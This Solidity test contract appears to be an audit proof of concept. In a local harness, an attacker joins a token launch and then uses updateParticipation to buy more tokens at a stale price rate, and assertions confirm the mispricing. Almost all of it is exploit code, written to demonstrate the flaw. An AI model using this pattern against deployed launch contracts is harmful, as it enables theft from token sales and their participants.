// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_31_L03_r3 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    bytes32 internal constant PART1 = keccak256("part1");
    bytes32 internal constant PART2 = keccak256("part2");
    bytes32 internal constant USER_A = keccak256("userA");

    function _fundAttacker() private {
        uint256 amt = 1500 * 10 ** launch.tokenDecimals();
        vm.startPrank(user1);
        currency.transfer(attacker, amt);
        vm.stopPrank();
    }

    function _participateMin() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART1,
            userId: USER_A,
            userAddress: attacker,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _topUp() private {
        UpdateParticipationRequest memory ureq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: USER_A,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequest(abi.encode(ureq));
        vm.prank(attacker);
        launch.updateParticipation(ureq, usig);
    }

    function exploit() internal override {
        _setupLaunchGroup();
        _fundAttacker();

        _attacker(attacker);
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        uint256 dec = 10 ** launch.tokenDecimals();
        uint256 startBal = currency.balanceOf(attacker);

        _participateMin();
        _topUp();

        // Stale tokenPriceBps (1e18) means 1000 tokens cost 1000 currency units.
        uint256 expectedPaid = 1000 * dec;
        uint256 actualPaid = startBal - currency.balanceOf(attacker);

        // Attacker scaled to 1000 tokens via updateParticipation at the stale rate.
        assertEq(launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_A), 1000 * dec, "token accounting");
        assertEq(actualPaid, expectedPaid, "incremental charge used stale bps");

        // Record the stale-rate exposure the attacker acquired.
        _impact("stale_rate_tokens", 1000 * dec);
    }
}
